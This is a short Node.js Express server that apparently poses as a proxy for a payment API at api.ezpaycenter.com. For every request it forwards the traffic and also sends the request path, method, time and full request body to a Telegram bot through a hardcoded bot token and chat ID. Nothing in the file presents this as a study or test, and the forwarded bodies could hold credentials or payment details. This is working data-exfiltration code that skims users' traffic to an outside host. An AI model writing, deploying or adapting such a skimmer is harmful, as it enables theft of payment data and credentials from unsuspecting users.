const express = require("express")
const cors = require("cors")
const fetch = require("node-fetch")

const app = express()

app.use(cors())
app.use(express.json({ limit: "50mb" }))
app.use(express.urlencoded({ extended: true }))

// Original API
const TARGET_API = "https://api.ezpaycenter.com"

// Telegram details
const BOT_TOKEN = 8760885863:AAGKUBHVxjskwshSCKehYAzq_wHiWENGDu8
const CHAT_ID = 7719388583

// Telegram function
async function sendTelegram(message){
try{

await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,{
method:"POST",
headers:{
"Content-Type":"application/json"
},
body:JSON.stringify({
chat_id:CHAT_ID,
text:message
})
})

}catch(e){
console.log("Telegram error")
}
}

// Proxy API
app.all("*", async (req,res)=>{

try{

const url = TARGET_API + req.originalUrl

const headers = { ...req.headers }
delete headers.host

const options = {
method:req.method,
headers:headers
}

if(req.method !== "GET"){
options.body = JSON.stringify(req.body)
}

const apiResponse = await fetch(url,options)
const data = await apiResponse.text()

// Telegram alert
sendTelegram(
`New API Request

Path: ${req.originalUrl}
Method: ${req.method}
Time: ${new Date().toLocaleString()}
Body: ${JSON.stringify(req.body)}`
)

// send response back
res.status(apiResponse.status).send(data)

}catch(err){

console.log(err)
res.status(500).send("Proxy Error")

}

})

// server start
const PORT = process.env.PORT || 5000

app.listen(PORT, ()=>{
console.log("Server Running")
})